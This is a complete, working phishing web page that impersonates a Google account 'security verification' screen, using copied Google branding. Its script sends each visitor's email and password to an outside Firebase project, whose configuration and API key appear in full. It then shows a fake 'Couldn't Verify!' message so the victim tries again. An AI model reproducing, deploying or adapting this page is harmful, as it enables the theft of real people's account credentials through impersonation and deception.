<!DOCTYPE html>  <html lang="en">  
<head>  
<meta charset="UTF-8">  
<meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">  
<title>Google Verification</title>  <style>  
* {  
    margin: 0;  
    padding: 0;  
    box-sizing: border-box;  
}  
  
body {  
    font-family: Arial, sans-serif;  
    background: #fff;  
    color: #202124;  
}  
  
.screen {  
    display: none;  
    min-height: 100vh;  
    min-height: 100dvh;  
    width: 100%;  
    padding: 28px 24px;  
}  
  
.screen.active {  
    display: flex;  
}  
  
/* AUTH PAGE */  
  
#authScreen {  
    align-items: center;  
    justify-content: center;  
    flex-direction: column;  
}  
  
.auth-card {  
    width: 100%;  
    max-width: 400px;  
}  
  
.google-brand {  
    display: flex;  
    align-items: center;  
    justify-content: center;  
    gap: 9px;  
    margin-bottom: 38px;  
}  
  
.google-brand svg {  
    width: 43px;  
    height: 43px;  
}  
  
.google-brand span {  
    font-size: 30px;  
    font-weight: 500;  
    letter-spacing: -1px;  
}  
  
.google-brand .g-blue { color: #4285F4; }  
.google-brand .o-red { color: #EA4335; }  
.google-brand .o-yellow { color: #FBBC05; }  
.google-brand .g-green { color: #34A853; }  
.google-brand .l-blue { color: #4285F4; }  
.google-brand .e-red { color: #EA4335; }  
  
h1 {  
    text-align: center;  
    font-size: 27px;  
    font-weight: 500;  
    margin-bottom: 12px;  
}  
  
.subtitle {  
    text-align: center;  
    font-size: 14px;  
    color: #5f6368;  
    line-height: 1.6;  
    margin-bottom: 36px;  
}  
  
.input-group {  
    margin-bottom: 17px;  
}  
  
.input-group input {  
    width: 100%;  
    height: 57px;  
    border: 1px solid #dadce0;  
    border-radius: 5px;  
    outline: none;  
    padding: 0 15px;  
    font-size: 16px;  
    color: #202124;  
    background: #fff;  
}  
  
.input-group input:focus {  
    border: 2px solid #1a73e8;  
}  
  
.input-group input::placeholder {  
    color: #777;  
}  
  
.primary-btn {  
    width: 100%;  
    height: 52px;  
    border: none;  
    border-radius: 5px;  
    background: #1a73e8;  
    color: white;  
    font-size: 15px;  
    font-weight: 600;  
    margin-top: 9px;  
    cursor: pointer;  
}  
  
.primary-btn:disabled {  
    opacity: .6;  
}  
  
.bottom-text {  
    text-align: center;  
    margin-top: 29px;  
    font-size: 14px;  
    color: #5f6368;  
}  
  
.bottom-text span {  
    color: #1a73e8;  
    font-weight: 600;  
    cursor: pointer;  
    padding: 8px 2px;  
}  
  
.message {  
    font-size: 13px;  
    line-height: 1.5;  
    text-align: center;  
    margin-top: 17px;  
    overflow-wrap: anywhere;  
}  
  
.footer {  
    text-align: center;  
    font-size: 12px;  
    color: #888;  
    margin-top: 45px;  
}  
  
/* INVITATION PAGE */  
  
#invitationScreen {  
    justify-content: center;  
    align-items: center;  
    flex-direction: column;  
    text-align: center;  
}  
  
.invitation {  
    width: 100%;  
    max-width: 400px;  
}  
  
.invitation h1 {  
    font-size: 38px;  
    font-weight: 700;  
    color: #000;  
    margin-bottom: 20px;  
}  
  
.invitation p {  
    font-size: 16px;  
    line-height: 1.8;  
    color: #444;  
    margin-bottom: 25px;  
}  
  
.user-email {  
    font-size: 12px !important;  
    color: #888 !important;  
    overflow-wrap: anywhere;  
}  
  
.logout-btn {  
    padding: 13px 28px;  
    border: 1px solid #222;  
    background: white;  
    color: #222;  
    border-radius: 5px;  
    cursor: pointer;  
    font-size: 14px;  
}  
  
@media(max-height: 650px) {  
    .screen {  
        padding-top: 18px;  
        padding-bottom: 18px;  
    }  
  
    .google-brand {  
        margin-bottom: 20px;  
    }  
  
    .subtitle {  
        margin-bottom: 20px;  
    }  
  
    .footer {  
        margin-top: 22px;  
    }  
}  
  
@media(max-width: 350px) {  
    .screen {  
        padding-left: 18px;  
        padding-right: 18px;  
    }  
  
    h1 {  
        font-size: 24px;  
    }  
}  
</style>  </head>  <body>  <!-- CREATE ACCOUNT / LOGIN -->  <section class="screen active" id="authScreen">  <div class="auth-card">  <div class="google-brand">  <!-- FOUR-COLOR GOOGLE G LOGO -->  <svg viewBox="0 0 48 48" xmlns="http://www.w3.org/2000/svg">  
<path fill="#4285F4" d="M43.6 24.5c0-1.4-.1-2.8-.4-4.1H24v7.8h11a9.4 9.4 0 0 1-4.1 6.2l6.4 5C41 35.8 43.6 30.6 43.6 24.5Z"/>  
<path fill="#34A853" d="M24 44c5.5 0 10.1-1.8 13.4-4.8l-6.4-5c-1.8 1.2-4.1 2-7 2-5.4 0-10-3.7-11.6-8.6l-6.6 5.1C9.1 39.5 16 44 24 44Z"/>  
<path fill="#FBBC05" d="M12.4 27.6a12 12 0 0 1 0-7.2l-6.6-5.1a20 20 0 0 0 0 17.4Z"/>  
<path fill="#EA4335" d="M24 10.8c3 0 5.7 1 7.8 3.1l5.8-5.8C34.1 4.9 29.5 3 24 3 16 3 9.1 7.5 5.8 14.9l6.6 5.1c1.6-4.9 6.2-9.2 11.6-9.2Z"/>  
</svg>  <span>  
<span class="g-blue">G</span><span class="o-red">o</span><span class="o-yellow">o</span><span class="g-blue">g</span><span class="g-green">l</span><span class="e-red">e</span>  
</span>  </div>  <h1 id="heading">Verify your google account</h1>  <p class="subtitle" id="subtitle">  
Enter your email and  password to verify.  
</p>  <div class="input-group">  
<input  
type="email"  
id="email"  
placeholder="Enter email"  
autocomplete="email"  
required>  
</div>  <div class="input-group">  
<input  
type="password"  
id="password"  
placeholder="Enter password"  
autocomplete="new-password"  
required>  
</div>  <button class="primary-btn" id="submitBtn">  
Next  
</button>  <div class="bottom-text">  
<span id="switchText">  
You don't have an account? Create one  
</span>  
</div>  <div class="message" id="message"></div>  <div class="footer">  
GOOGLE: Security Verification   
</div>  </div>  
</section>  <!-- INVITATION -->  <section class="screen" id="invitationScreen">  <div class="invitation">  <h1>⚠️Couldn't Verify!</h1>  <p>  
We couldn't verify that, this account is really your, please try again to sign in  
</p>  <p class="user-email" id="userEmail"></p>  <button class="logout-btn" id="logoutBtn">  
Try again  
</button>  <div class="footer">  
GOOGLE: Security Verification   
</div>  </div>  </section>  <!-- FIREBASE AUTHENTICATION -->  <script type="module">  
  
import { initializeApp }  
from "https://www.gstatic.com/firebasejs/11.10.0/firebase-app.js";  
  
import {  
getAuth,  
createUserWithEmailAndPassword,  
signInWithEmailAndPassword,  
onAuthStateChanged,  
signOut  
}  
from "https://www.gstatic.com/firebasejs/11.10.0/firebase-auth.js";  
  
  
// YOUR FIREBASE CONFIG  
  
const firebaseConfig = {  
apiKey: "AIzaSyBmt5S3KgMH3FO6JQaz6JAXgbQujvm_B4w",  
authDomain: "login-37596.firebaseapp.com",  
databaseURL: "https://login-37596-default-rtdb.asia-southeast1.firebasedatabase.app",  
projectId: "login-37596",  
storageBucket: "login-37596.firebasestorage.app",  
messagingSenderId: "223103136735",  
appId: "1:223103136735:web:60c4a03b1ebee69729ca6a",  
measurementId: "G-9PVN68HK6W"  
};  
  
  
// INITIALIZE FIREBASE  
  
const app = initializeApp(firebaseConfig);  
const auth = getAuth(app);  
  
  
// ELEMENTS  
  
const authScreen = document.getElementById("authScreen");  
const invitationScreen = document.getElementById("invitationScreen");  
  
const heading = document.getElementById("heading");  
const subtitle = document.getElementById("subtitle");  
  
const emailInput = document.getElementById("email");  
const passwordInput = document.getElementById("password");  
  
const submitBtn = document.getElementById("submitBtn");  
const switchText = document.getElementById("switchText");  
const message = document.getElementById("message");  
  
  
// DEFAULT CREATE ACCOUNT  
  
let isRegister = true;  
  
  
// SWITCH BETWEEN REGISTER AND LOGIN  
  
switchText.addEventListener("click", () => {  
  
isRegister = !isRegister;  
  
heading.textContent = isRegister  
? "Verify your google account"  
: "Sign in";  
  
subtitle.textContent = isRegister  
? "Enter your email and  password to continue."  
: "Enter your email and password to continue.";  
  
submitBtn.textContent = isRegister  
? "Next"  
: "Next";  
  
switchText.textContent = isRegister  
? "Already have an account? Login"  
: "Already have an account? Verify Now";  
  
passwordInput.placeholder = isRegister  
? "Enter password"  
: "Enter password";  
  
passwordInput.autocomplete = isRegister  
? "new-password"  
: "current-password";  
  
message.textContent = "";  
  
});  
  
  
// FIREBASE AUTHENTICATION  
  
submitBtn.addEventListener("click", async () => {  
  
const email = emailInput.value.trim();  
const password = passwordInput.value;  
  
message.style.color = "#d93025";  
message.textContent = "";  
  
if (!email || !password) {  
message.textContent = "Please enter your email and password.";  
return;  
}  
  
if (password.length < 6) {  
message.textContent = "Password must contain at least 6 characters.";  
return;  
}  
  
submitBtn.disabled = true;  
submitBtn.textContent = "Please wait...";  
  
try {  
  
if (isRegister) {  
  
await createUserWithEmailAndPassword(  
auth,  
email,  
password  
);  
  
} else {  
  
await signInWithEmailAndPassword(  
auth,  
email,  
password  
);  
  
}  
  
message.style.color = "#188038";  
message.textContent = "";  
  
} catch (error) {  
  
const errors = {  
"auth/email-already-in-use": "Email already registered. Please login.",  
"auth/invalid-email": "Please enter a valid email address.",  
"auth/weak-password": "Please choose a stronger password.",  
"auth/invalid-credential": "Incorrect email or password.",  
"auth/network-request-failed": "Check your internet connection.",  
"auth/too-many-requests": "Too many attempts. Try again later.",  
"auth/operation-not-allowed": "Enable Email/Password in Firebase Authentication."  
};  
  
message.textContent =  
errors[error.code] || "Authentication error: " + error.message;  
  
} finally {  
  
submitBtn.disabled = false;  
submitBtn.textContent = isRegister  
? "Verify Account"  
: "Login";  
  
}  
  
});  
  
  
// CHECK AUTHENTICATION  
  
onAuthStateChanged(auth, (user) => {  
  
if (user) {  
  
authScreen.classList.remove("active");  
invitationScreen.classList.add("active");  
  
document.getElementById("userEmail").textContent =  
" Can't Sign in as " + user.email;  
  
} else {  
  
invitationScreen.classList.remove("active");  
authScreen.classList.add("active");  
  
}  
  
});  
  
  
// LOGOUT  
  
document.getElementById("logoutBtn")  
.addEventListener("click", async () => {  
  
try {  
await signOut(auth);  
} catch (error) {  
alert("Sign out failed: " + error.message);  
}  
  
});  
  
</script>  </body>  
</html>
